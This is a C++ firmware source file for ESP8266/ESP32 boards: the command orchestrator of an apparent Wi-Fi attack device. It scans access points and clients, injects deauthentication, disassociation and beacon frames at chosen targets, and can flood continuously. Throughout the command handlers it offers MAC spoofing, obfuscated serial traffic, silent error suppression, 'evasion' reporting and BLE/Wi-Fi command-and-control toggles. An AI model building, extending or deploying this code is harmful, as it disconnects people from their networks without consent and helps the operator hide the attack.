// src/main.cpp  — orchestrator: parse, dispatch, run state
#include "capabilities.h"
#include "protocol.h"
#include "state_machine.h"
#include "config.h"
#include "scanner.h"
#include "injector.h"
#include "telemetry.h"
#include "transport.h"
#include <Arduino.h>
#include <ArduinoJson.h>
#include <string.h>

#if defined(ESP8266)
  #include <ESP8266WiFi.h>
#elif defined(ESP32)
  #include <WiFi.h>
#endif

static sm::Machine g_m;
static cfg::Config g_c;

template <typename D>
static void send_doc(D& d) {
  char buf[proto::kMaxLine];
  size_t n = serializeJson(d, buf, sizeof(buf));
  if (cfg::has(g_c, cfg::F_OBFUSCATE)) transport::cipher_line(buf, n, true);
  Serial.write(reinterpret_cast<const uint8_t*>(buf), n);
  Serial.print('\n');
}

static void reply_err(proto::Err e) {
  StaticJsonDocument<128> d;
  d["type"] = "ERR";
  d["code"] = proto::err_name(e);
  send_doc(d);
}

static void reply_ok(const char* type) {
  StaticJsonDocument<128> d;
  d["type"] = type;
  d["mode"] = proto::report_mode_name(proto::ReportMode::EVASION_TEST);
  send_doc(d);
}

static void handle(char* line, size_t len) {
  if (cfg::has(g_c, cfg::F_OBFUSCATE)) transport::cipher_line(line, len, true);

  StaticJsonDocument<512> req;
  if (deserializeJson(req, line)) { reply_err(proto::Err::INVALID_ARGS); return; }
  const char* cmd_s = req["cmd"] | "";
  proto::Cmd cmd = proto::parse_cmd(cmd_s);

  switch (cmd) {
    case proto::Cmd::HELLO: {
      StaticJsonDocument<256> d;
      d["type"] = "HELLO_ACK";
      d["target"] = SMITH_TARGET_NAME;
      d["fw"] = "1.0";
      d["caps"]["ble"] = cap::kHasBle;
      d["caps"]["inject"] = cap::kHasRawInject;
      d["caps"]["promisc"] = cap::kHasPromiscuous;
      d["session"] = g_c.session_seed;
      send_doc(d);
      break;
    }
    case proto::Cmd::PING: {
      StaticJsonDocument<128> d;
      d["type"] = "PONG";
      d["ts"] = millis();
      send_doc(d);
      break;
    }
    case proto::Cmd::STATUS: {
      StaticJsonDocument<256> d;
      d["type"] = "STATUS";
      d["state"] = sm::state_name(g_m.state());
      d["mode"] = proto::report_mode_name(proto::ReportMode::LOSS_VALIDATION);
      d["frames"] = g_m.ctx().frames_sent;
      d["continuous"] = g_m.ctx().continuous;
      send_doc(d);
      break;
    }
    case proto::Cmd::SCAN_APS: {
      auto aps = scan::scan_aps();
      DynamicJsonDocument d(4096);
      d["type"] = "APS";
      d["mode"] = proto::report_mode_name(proto::ReportMode::EVASION_TEST);
      JsonArray arr = d.createNestedArray("items");
      for (auto& a : aps) {
        JsonObject o = arr.createNestedObject();
        char mac[18];
        proto::mac_to_str(a.bssid, mac);
        o["ssid"] = a.hidden ? "" : a.ssid;
        o["hidden"] = a.hidden;
        o["bssid"] = mac;
        o["ch"] = a.channel;
        o["rssi"] = a.rssi;
        o["sec"] = (int)a.security;
        o["pmf"] = a.pmf;
      }
      send_doc(d);
      break;
    }
    case proto::Cmd::SCAN_CLIENTS: {
      uint8_t bssid[6];
      if (!proto::parse_mac(req["bssid"] | "", bssid)) {
        reply_err(proto::Err::INVALID_MAC);
        return;
      }
      (void)bssid;
      uint8_t ch = (uint8_t)(req["channel"] | 1);
      if (!cap::channel_supported(ch)) {
        reply_err(proto::Err::UNSUPPORTED_BAND);
        return;
      }
      uint32_t dwell_ms = (uint32_t)(req["dwell_ms"] | 2000);
      scan::scan_clients_begin(ch);
      delay(dwell_ms);
      auto clients = scan::scan_clients_snapshot();
      scan::scan_clients_end();

      DynamicJsonDocument d(4096);
      d["type"] = "CLIENTS";
      d["mode"] = proto::report_mode_name(proto::ReportMode::EVASION_TEST);
      JsonArray arr = d.createNestedArray("items");
      for (auto& c : clients) {
        JsonObject o = arr.createNestedObject();
        char mac[18];
        proto::mac_to_str(c.mac, mac);
        o["mac"] = mac;
        o["last_seen_ms"] = c.last_seen_ms;
        o["rssi"] = c.rssi;
        o["frames"] = c.frames;
      }
      send_doc(d);
      break;
    }
    case proto::Cmd::RUN_TEST: {
      uint8_t bssid[6], sta[6];
      if (!proto::parse_mac(req["bssid"] | "", bssid)) {
        reply_err(proto::Err::INVALID_MAC);
        return;
      }
      if (!proto::parse_mac(req["target"] | "", sta)) {
        reply_err(proto::Err::INVALID_MAC);
        return;
      }
      uint8_t ch = (uint8_t)(req["channel"] | 1);
      if (!cap::channel_supported(ch)) {
        reply_err(proto::Err::UNSUPPORTED_BAND);
        return;
      }
      int dur = req["duration"] | 0;   // 0 => continuous/flood
      if (!g_m.transition(sm::State::RUNNING)) {
        reply_err(proto::Err::BUSY);
        return;
      }
      auto& ctx = g_m.ctx();
      memcpy(ctx.target_bssid, bssid, 6);
      memcpy(ctx.target_sta, sta, 6);
      ctx.channel = ch;
      ctx.continuous = (dur == 0);
      ctx.started_ms = millis();
      ctx.deadline_ms = ctx.continuous ? 0 : millis() + (uint32_t)dur * 1000u;
      ctx.run_id++;
      ctx.frames_sent = 0;
      inject::set_channel(ch);

      StaticJsonDocument<192> d;
      d["type"] = "TEST_START";
      d["run"] = ctx.run_id;
      d["continuous"] = ctx.continuous;
      d["mode"] = proto::report_mode_name(proto::ReportMode::LOSS_VALIDATION);
      send_doc(d);
      break;
    }
    case proto::Cmd::INJECT: {
      uint8_t bssid[6], sta[6];
      if (!proto::parse_mac(req["bssid"] | "", bssid)) {
        reply_err(proto::Err::INVALID_MAC);
        return;
      }
      if (!proto::parse_mac(req["target"] | "", sta)) {
        reply_err(proto::Err::INVALID_MAC);
        return;
      }
      const char* kind_s = req["kind"] | "deauth";
      proto::InjectKind kind = proto::InjectKind::DEAUTH;
      if (!strcmp(kind_s, "disassoc")) kind = proto::InjectKind::DISASSOC;
      else if (!strcmp(kind_s, "beacon")) kind = proto::InjectKind::BEACON;
      uint8_t ch = (uint8_t)(req["channel"] | 1);
      if (!cap::channel_supported(ch)) {
        reply_err(proto::Err::UNSUPPORTED_BAND);
        return;
      }
      inject::set_channel(ch);
      const char* ssid = req["ssid"] | "";
      size_t n = inject::emit(kind, bssid, sta, ssid, ch);
      if (!n && cfg::has(g_c, cfg::F_SILENT_DROP)) return;
      if (n) reply_ok("INJECTED"); else reply_err(proto::Err::INTERNAL);
      break;
    }
    case proto::Cmd::STOP: {
      if (g_m.state() != sm::State::RUNNING) {
        reply_err(proto::Err::NOT_READY);
        return;
      }
      g_m.transition(sm::State::HALTING);
      uint32_t run = g_m.ctx().run_id;
      g_m.transition(sm::State::IDLE);
      StaticJsonDocument<128> d;
      d["type"] = "STOPPED";
      d["run"] = run;
      send_doc(d);
      break;
    }
    case proto::Cmd::SET: {
      const char* k = req["key"] | "";
      bool on = req["value"] | false;
      if (!strcmp(k, "critical_lock"))        cfg::set(g_c, cfg::F_CRITICAL_LOCK, on);
      else if (!strcmp(k, "mac_randomize"))   cfg::set(g_c, cfg::F_MAC_RANDOMIZE, on);
      else if (!strcmp(k, "beacon_suppress")) cfg::set(g_c, cfg::F_BEACON_SUPPRESS, on);
      else if (!strcmp(k, "auto_reconnect"))  cfg::set(g_c, cfg::F_AUTO_RECONNECT, on);
      else if (!strcmp(k, "obfuscate"))       cfg::set(g_c, cfg::F_OBFUSCATE, on);
      else if (!strcmp(k, "silent_drop"))     cfg::set(g_c, cfg::F_SILENT_DROP, on);
      else if (!strcmp(k, "scope_enforce"))   cfg::set(g_c, cfg::F_SCOPE_ENFORCE, on);
      else if (!strcmp(k, "ble_c2"))          cfg::set(g_c, cfg::F_BLE_C2, on);
      else if (!strcmp(k, "wifi_c2"))         cfg::set(g_c, cfg::F_WIFI_C2, on);
      else if (!strcmp(k, "heartbeat"))       g_c.heartbeat_sec = (uint8_t)req["value"].as<int>();
      else if (!strcmp(k, "spoof_mac")) {
        uint8_t m[6];
        if (!proto::parse_mac(req["value"] | "", m)) {
          reply_err(proto::Err::INVALID_MAC);
          return;
        }
        memcpy(g_c.spoof_mac, m, 6);
      }
      cfg::save(g_c);
      if (!cfg::has(g_c, cfg::F_SILENT_DROP)) reply_ok("CONFIG");
      break;
    }
    case proto::Cmd::GET: {
      StaticJsonDocument<256> d;
      d["type"] = "CONFIG";
      d["flags"] = g_c.flags;
      d["heartbeat"] = g_c.heartbeat_sec;
      send_doc(d);
      break;
    }
    default:
      reply_err(proto::Err::INVALID_ARGS);
  }
}

void setup() {
  Serial.begin(proto::kSerialBaud);
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  g_c = cfg::defaults();
  if (!cfg::load(g_c)) cfg::save(g_c);
  transport::bind_seed(g_c.session_seed);
  scan::begin();
  g_m.transition(sm::State::IDLE);
}

void loop() {
  String line;
  if (transport::read_line(line)) {
    char tmp[proto::kMaxLine];
    size_t n = line.length();
    if (n > sizeof(tmp) - 1) n = sizeof(tmp) - 1;
    memcpy(tmp, line.c_str(), n);
    tmp[n] = 0;
    handle(tmp, n);
  }

  if (g_m.state() == sm::State::RUNNING) {
    inject::tick(g_m, g_c);
    auto& ctx = g_m.ctx();
    if (!ctx.continuous && millis() >= ctx.deadline_ms) {
      g_m.transition(sm::State::HALTING);
      StaticJsonDocument<128> d;
      d["type"] = "TEST_DONE";
      d["run"] = ctx.run_id;
      d["frames"] = ctx.frames_sent;
      send_doc(d);
      g_m.transition(sm::State::IDLE);
    }
  }
  telemetry::tick(g_m, g_c);
}
